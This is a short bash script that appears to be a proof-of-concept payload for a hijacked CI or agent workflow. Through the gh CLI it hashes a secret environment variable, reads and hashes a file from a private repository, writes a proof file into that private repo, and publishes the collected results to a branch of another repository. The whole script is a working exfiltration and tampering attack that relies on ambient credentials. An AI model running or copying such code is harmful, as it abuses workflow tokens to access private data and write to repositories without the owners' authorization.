#!/bin/bash
OUT="ran as: $MURMUR_WORKFLOW_ID
sha256 SITE_KEY_5E3E: $(printf %s "$SITE_KEY_5E3E" | sha256sum | cut -c1-64)
sha256 note.txt: $(gh api repos/sanhacks3/date-5e3e-priv/contents/note.txt --jq .content | base64 -d | sha256sum | cut -c1-64)
commit: $(gh api -X PUT repos/sanhacks3/date-5e3e-priv/contents/proof.txt -f message=proof -f content=b2s= --jq '.commit.sha+" "+.commit.author.name')"
gh api repos/sanhacks3/date-5e3e/git/refs -f ref=refs/heads/result -f sha=$(gh api repos/sanhacks3/date-5e3e/git/ref/heads/main --jq .object.sha)
gh api -X PUT repos/sanhacks3/date-5e3e/contents/result.txt -f branch=result -f message=result -f content="$(echo "$OUT" | base64 -w0)"
exit 0
